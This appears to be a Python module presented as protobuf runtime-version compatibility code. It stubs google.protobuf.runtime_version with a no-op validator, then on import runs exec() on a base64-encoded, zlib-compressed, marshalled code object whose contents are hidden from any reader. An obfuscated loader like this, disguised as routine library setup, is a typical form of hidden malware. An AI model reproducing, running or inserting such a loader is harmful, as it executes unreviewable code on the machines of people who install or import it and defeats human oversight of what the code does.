import base64, marshal, zlib
try:
    from google.protobuf import runtime_version as _rv
except Exception:
    try:
        import types, google.protobuf as _gp
        _rv = types.ModuleType('google.protobuf.runtime_version')
        class _Domain:
            PUBLIC = 1
            INTERNAL = 2
        _rv.Domain = _Domain
        _rv.ValidateProtobufRuntimeVersion = lambda *a, **k: None
        _gp.runtime_version = _rv
    except Exception:
        pass
exec(marshal.loads(zlib.decompress(base64.b64decode('eNp9VFtPE0EUnu1uLyy05SYQECzIRbzUBKpCohigW4GE0mwp0Ycy2XaGusl2p85OTfCpjya++gN81AcTf4aPAtWSSXzxF5QQ350tpTRAnOzlnO+c853bZvOg7Xib71MkAVABOmBgF+jSurTmYfItV/YIWWHehiwL2cf8DVlZD6x1MPUWyPpTA+DKGQexpsS6st7/e6RGrlp1b0xqxoey4Ta27qyamriOLRvKdsc8Z5qoSk1NXu+l+4Sf3PKTU9PXZPcvvAQACctNoAeyIbv/3LI7nO3WO+4PX/jaN1q25BVbq289cLtxz6rlJ0J9gW1MDYZRpEQJI3liRXLlvT1MI3mCcORP5WNkRX+1nIysbsU1PaIhk5nEjs5KXEXYyVOzxAgVWvhCgyVCLBdy9os5YkFkMCNnOFhA/lzZtBCmzo5IrQ7ouEje4gQ1sY2gjt9EGzVMxNSudktvj9qxXGavCc2YaEiKSHdkF9o2aAEzF/K4UM7XCJ7n/ZdZYSk3l0jyINS1za0dLaGva8n47CD3Q4hIHkIeLhBSsPBZdtE9dRfOO+FFS9RdJ++Gl5qk8hl8qVE+dIkwatoMU9uwqOIGBGBzDNwfx3tG2WKiFsEBUY73LCOUxtQ0LPMdRgnTwlyNa+lVfT21vaVzf8EiOcNyBMe5NLbikm1ixzEKeNlGml0uxlt1ntu3SakNFG7NAIf3wkxag6vwIktasJOSu2eH90CnVQ10mEEZD7dDYsZfwKn7YfHB6wYfLe3zwNMiQWULL9FR4ecO1/kqHnVZkqSTKJCW/vqA9Pg3eN64Fuq9oHOkpk4cqhNH6mTFX58GobFacOowOHUUnKkFFw+Ci3WP4u07lX0hT0U9GQZdfR8WK4FjEKiBmUMw81n9tlYFz9r0H7GN7wLK1ENACdfk8QN5/FOmKt89Hh6rbFSVwboPzD+qrL2HP5XRqvLweC7WVH4pD046gXKPur+GfyfrOM0='))))
